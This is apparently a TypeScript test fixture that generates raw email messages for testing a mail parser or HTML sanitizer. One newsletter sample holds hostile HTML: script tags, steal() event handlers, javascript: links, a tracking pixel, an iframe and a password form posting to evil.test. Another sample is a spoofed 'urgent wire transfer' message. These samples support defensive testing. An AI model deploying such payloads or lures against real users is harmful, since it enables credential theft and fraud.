import { Buffer } from 'node:buffer'

export const ME = 'me@example.test'

export interface CorpusMessage {
    name: string
    from: string
    raw: Buffer
}

function eml(headers: string[], body: string | Buffer) {
    const head = Buffer.from(`${headers.join('\r\n')}\r\n\r\n`, 'latin1')
    return Buffer.concat([head, typeof body === 'string' ? Buffer.from(body, 'utf8') : body])
}

function base64Lines(bytes: Buffer) {
    return bytes.toString('base64').replace(/.{76}/gu, '$&\r\n')
}

function headers(name: string, subject: string, extra: string[] = []) {
    return [
        `From: ${name} Sender <${name}@sender.test>`,
        `To: Me <${ME}>`,
        `Subject: ${subject}`,
        `Message-ID: <${name}@sender.test>`,
        'Date: Wed, 09 Dec 2026 12:00:00 +0000',
        'MIME-Version: 1.0',
        ...extra,
    ]
}

const PNG = Buffer.from(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==',
    'base64'
)

const NEWSLETTER_HTML = `<!DOCTYPE html>
<html><head>
<meta http-equiv="refresh" content="0; url=https://evil.test/">
<title>Weekly digest</title>
<style>.card { padding: 12px; } @import url(https://tracker.test/x.css);</style>
<link rel="stylesheet" href="https://tracker.test/style.css">
<script>alert('head script')</script>
</head>
<body style="background:#f4f4f4" onload="steal()">
<div style="display:none">Fresh picks for this week${'&zwnj;&nbsp;'.repeat(60)}</div>
<!-- tracking comment -->
<table class="card"><tr><td background="https://cdn.sender.test/bg.png">
<h1 onclick="steal()">This week in widgets</h1>
<p>Read the <a href="https://sender.test/article?id=1&amp;utm=mail">full story</a>.</p>
<p><a href="javascript:steal()">Do not click</a> <a href=" JAVASCRIPT:steal()">Nor this</a></p>
<img src="https://cdn.sender.test/hero.png?w=600&amp;h=300" srcset="https://cdn.sender.test/hero@2x.png 2x" alt="Hero">
<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="svg data">
<img src="https://tracker.test/open.gif?u=123" width="1" height="1" alt="">
<iframe src="https://evil.test/frame"></iframe>
<form action="https://evil.test/collect"><input name="password"><button>Send</button></form>
<svg><a xlink:href="javascript:steal()"><text>svg link</text></a></svg>
<script>document.write('body script')</script>
</td></tr></table>
</body></html>`

export function buildCorpus(): CorpusMessage[] {
    const sjisBody = Buffer.from([
        0x93, 0xfa, 0x96, 0x7b, 0x8c, 0xea, 0x82, 0xcc, 0x83, 0x65, 0x83, 0x58, 0x83, 0x67, 0x82,
        0xc5, 0x82, 0xb7,
    ])
    const iso2022Subject = Buffer.from([
        0x1b, 0x24, 0x42, 0x46, 0x7c, 0x4b, 0x5c, 0x38, 0x6c, 0x1b, 0x28, 0x42,
    ])
    const cp1252Body = Buffer.concat([
        Buffer.from('He said ', 'latin1'),
        Buffer.from([0x93]),
        Buffer.from('hello', 'latin1'),
        Buffer.from([0x94]),
        Buffer.from(' and paid 5', 'latin1'),
        Buffer.from([0x80]),
        Buffer.from('.\r\n', 'latin1'),
    ])
    const largeAttachment = Buffer.alloc(14_500_000, 7)
    const forwardedInner = [
        'From: Inner <inner@sender.test>',
        'To: Someone <someone@sender.test>',
        'Subject: The inner message',
        'Message-ID: <inner@sender.test>',
        '',
        'This is the message that was forwarded.',
    ].join('\r\n')

    return [
        {
            name: 'plain',
            from: 'plain@sender.test',
            raw: eml(
                headers('plain', 'Plain text hello', [
                    'Content-Type: text/plain; charset=us-ascii',
                ]),
                [
                    'Hi,',
                    '',
                    'This is a plain message about pineapples.',
                    '',
                    '> an old quoted line',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'utf8',
            from: 'utf8@sender.test',
            raw: eml(
                headers('utf8', '=?UTF-8?B?Q2Fmw6kgw6AgbGEgY3LDqG1lIOKYlQ==?=', [
                    'Content-Type: text/plain; charset=utf-8',
                    'Content-Transfer-Encoding: quoted-printable',
                ]),
                'Caf=C3=A9 cr=C3=A8me and a coffee =E2=98=95 for J=C3=B6rg.\r\n'
            ),
        },
        {
            name: 'latin1',
            from: 'latin1@sender.test',
            raw: eml(
                headers('latin1', '=?ISO-8859-1?Q?Men=FC_du_jour?=', [
                    'Content-Type: text/plain; charset=iso-8859-1',
                    'Content-Transfer-Encoding: quoted-printable',
                ]),
                "Le menu: soupe =E0 l'oignon et cr=E8me br=FBl=E9e.\r\n"
            ),
        },
        {
            name: 'cp1252',
            from: 'cp1252@sender.test',
            raw: eml(
                headers('cp1252', 'Smart quotes', [
                    'Content-Type: text/plain; charset=windows-1252',
                    'Content-Transfer-Encoding: 8bit',
                ]),
                cp1252Body
            ),
        },
        {
            name: 'sjis',
            from: 'sjis@sender.test',
            raw: eml(
                headers('sjis', `=?ISO-2022-JP?B?${iso2022Subject.toString('base64')}?=`, [
                    'Content-Type: text/plain; charset=Shift_JIS',
                    'Content-Transfer-Encoding: base64',
                ]),
                `${base64Lines(sjisBody)}\r\n`
            ),
        },
        {
            name: 'newsletter',
            from: 'newsletter@sender.test',
            raw: eml(
                headers('newsletter', 'This week in widgets', [
                    'Content-Type: text/html; charset=utf-8',
                    'List-Unsubscribe: <https://sender.test/unsubscribe?u=1>, <mailto:unsubscribe@sender.test>',
                ]),
                NEWSLETTER_HTML
            ),
        },
        {
            name: 'alternative',
            from: 'alice@sender.test',
            raw: eml(
                headers('alternative', 'Lunch on Friday?', [
                    'Content-Type: multipart/alternative; boundary="alt"',
                ]),
                [
                    '--alt',
                    'Content-Type: text/plain; charset=utf-8',
                    '',
                    'Are you free for lunch on Friday? The new ramen place.',
                    '--alt',
                    'Content-Type: text/html; charset=utf-8',
                    '',
                    '<p>Are you free for <b>lunch</b> on Friday? The new ramen place.</p>',
                    '--alt--',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'related',
            from: 'related@sender.test',
            raw: eml(
                headers('related', 'Inline logo', [
                    'Content-Type: multipart/related; boundary="rel"',
                ]),
                [
                    '--rel',
                    'Content-Type: text/html; charset=utf-8',
                    '',
                    '<p>Our logo:</p><img src="cid:logo@sender.test" alt="Logo"><p>Thanks</p>',
                    '--rel',
                    'Content-Type: image/png',
                    'Content-ID: <logo@sender.test>',
                    'Content-Disposition: inline; filename="logo.png"',
                    'Content-Transfer-Encoding: base64',
                    '',
                    base64Lines(PNG),
                    '--rel--',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'pdf',
            from: 'billing@sender.test',
            raw: eml(
                headers('pdf', 'Your invoice', ['Content-Type: multipart/mixed; boundary="mix"']),
                [
                    '--mix',
                    'Content-Type: text/plain; charset=utf-8',
                    '',
                    'Your invoice for December is attached.',
                    '--mix',
                    'Content-Type: application/pdf; name="invoice-december.pdf"',
                    'Content-Disposition: attachment; filename="invoice-december.pdf"',
                    'Content-Transfer-Encoding: base64',
                    '',
                    base64Lines(Buffer.from('%PDF-1.4\n% fake invoice\n%%EOF\n')),
                    '--mix--',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'calendar',
            from: 'calendar@sender.test',
            raw: eml(
                headers('calendar', 'Invitation: Planning', [
                    'Content-Type: multipart/mixed; boundary="cal"',
                ]),
                [
                    '--cal',
                    'Content-Type: text/plain; charset=utf-8',
                    '',
                    'You are invited to Planning on Monday.',
                    '--cal',
                    'Content-Type: text/calendar; charset=utf-8; method=REQUEST',
                    'Content-Disposition: attachment; filename="invite.ics"',
                    '',
                    'BEGIN:VCALENDAR',
                    'METHOD:REQUEST',
                    'BEGIN:VEVENT',
                    'SUMMARY:Planning',
                    'DTSTART:20261214T090000Z',
                    'END:VEVENT',
                    'END:VCALENDAR',
                    '--cal--',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'malformed',
            from: 'broken@sender.test',
            raw: Buffer.concat([
                Buffer.from(
                    [
                        'From: Broken <broken@sender.test>',
                        `To: ${ME}`,
                        'Message-ID: <malformed@sender.test>',
                        'Content-Type: multipart/mixed; boundary="never-closed"',
                        '',
                    ].join('\r\n'),
                    'latin1'
                ),
                Buffer.from('Subject: Raw 8-bit ümlaut subject\r\n', 'utf8'),
                Buffer.from(
                    [
                        '',
                        '--never-closed',
                        'Content-Type: text/plain',
                        'Content-Transfer-Encoding: base64',
                        '',
                        'VGhpcyBpcyBicm9rZW4gYmFzZTY0!!!@@@',
                        '--never-closed',
                        'Content-Type: text/plain',
                        '',
                        'Second part survives.',
                    ].join('\r\n'),
                    'latin1'
                ),
            ]),
        },
        {
            name: 'reply',
            from: 'alice@sender.test',
            raw: eml(
                [
                    'From: Alice <alice@sender.test>',
                    `To: Me <${ME}>`,
                    'Subject: Re: Lunch on Friday?',
                    'Message-ID: <reply@sender.test>',
                    'In-Reply-To: <alternative@sender.test>',
                    'References: <alternative@sender.test>',
                    'Date: Wed, 09 Dec 2026 13:00:00 +0000',
                    'Content-Type: text/plain; charset=utf-8',
                ],
                [
                    'Never mind, I booked a table for noon.',
                    '',
                    'On Wed, Dec 9, 2026 at 12:00 Alice <alice@sender.test> wrote:',
                    '> Are you free for lunch on Friday?',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'forwarded',
            from: 'forwarder@sender.test',
            raw: eml(
                headers('forwarded', 'Fwd: The inner message', [
                    'Content-Type: multipart/mixed; boundary="fwd"',
                ]),
                [
                    '--fwd',
                    'Content-Type: text/plain',
                    '',
                    'See the message below.',
                    '--fwd',
                    'Content-Type: message/rfc822',
                    'Content-Disposition: attachment; filename="inner.eml"',
                    '',
                    forwardedInner,
                    '--fwd--',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'dmarc-fail',
            from: 'ceo@sender.test',
            raw: eml(
                [
                    'Authentication-Results: mx.cloudflare.net; dkim=fail header.d=sender.test; spf=softfail smtp.mailfrom=sender.test; dmarc=fail header.from=sender.test policy.dmarc=none',
                    ...headers('dmarc-fail', 'Urgent wire transfer', ['Content-Type: text/plain']),
                    'Authentication-Results: mx.cloudflare.net; dmarc=pass',
                ],
                'Please send the money today.\r\n'
            ),
        },
        {
            name: 'large',
            from: 'large@sender.test',
            raw: eml(
                headers('large', 'A 20 MB message', [
                    'Content-Type: multipart/mixed; boundary="big"',
                ]),
                [
                    '--big',
                    'Content-Type: text/plain',
                    '',
                    'The archive is attached.',
                    '--big',
                    'Content-Type: application/zip; name="archive.zip"',
                    'Content-Disposition: attachment; filename="archive.zip"',
                    'Content-Transfer-Encoding: base64',
                    '',
                    base64Lines(largeAttachment),
                    '--big--',
                    '',
                ].join('\r\n')
            ),
        },
        {
            name: 'gmail-reply',
            from: 'gmail@sender.test',
            raw: eml(
                headers('gmail-reply', 'Re: The garden plan', [
                    'In-Reply-To: <garden-plan@elsewhere.test>',
                    'Content-Type: text/html; charset=utf-8',
                ]),
                '<div dir="ltr">Sounds good, I will bring the seeds.</div><br><div class="gmail_quote gmail_quote_container"><div dir="ltr" class="gmail_attr">On Tue, Dec 8, 2026 at 9:14 AM Rosa &lt;<a href="mailto:rosa@elsewhere.test">rosa@elsewhere.test</a>&gt; wrote:<br></div><blockquote class="gmail_quote" style="margin:0px 0px 0px 0.8ex;border-left:1px solid rgb(204,204,204);padding-left:1ex"><div dir="ltr">Shall we plant the tomatoes on Saturday?</div></blockquote></div>\r\n'
            ),
        },
        {
            name: 'outlook-reply',
            from: 'outlook@sender.test',
            raw: eml(
                headers('outlook-reply', 'Re: Budget for next year', [
                    'In-Reply-To: <budget@elsewhere.test>',
                    'Content-Type: text/html; charset=utf-8',
                ]),
                '<html><head><style type="text/css" style="display:none;">P {margin-top:0;margin-bottom:0;}</style></head><body dir="ltr"><div style="font-family: Aptos, Calibri, Helvetica, sans-serif; font-size: 12pt;">The numbers look right to me.</div><div id="appendonsend"></div><hr style="display:inline-block;width:98%" tabindex="-1"><div id="divRplyFwdMsg" dir="ltr"><font face="Calibri, sans-serif" style="font-size:11pt" color="#000000"><b>From:</b> Ines &lt;ines@elsewhere.test&gt;<br><b>Sent:</b> Tuesday, December 8, 2026 4:02 PM<br><b>To:</b> Me &lt;me@example.test&gt;<br><b>Subject:</b> Budget for next year</font><div>&nbsp;</div></div><div><div dir="ltr">Can you check the budget before Friday?</div></div></body></html>\r\n'
            ),
        },
        {
            name: 'apple-reply',
            from: 'apple@sender.test',
            raw: eml(
                headers('apple-reply', 'Re: Photos from the trip', [
                    'In-Reply-To: <trip-photos@elsewhere.test>',
                    'Content-Type: text/html; charset=utf-8',
                ]),
                '<html><head><meta http-equiv="content-type" content="text/html; charset=utf-8"></head><body style="overflow-wrap: break-word; -webkit-nbsp-mode: space; line-break: after-white-space;">They came out great, thank you!<br id="lineBreakAtBeginningOfMessage"><div><br><blockquote type="cite"><div>On 8 Dec 2026, at 18:30, Hiro &lt;hiro@elsewhere.test&gt; wrote:</div><br class="Apple-interchange-newline"><div><div>Here are the photos from the trip.</div></div></blockquote></div><br></body></html>\r\n'
            ),
        },
    ]
}
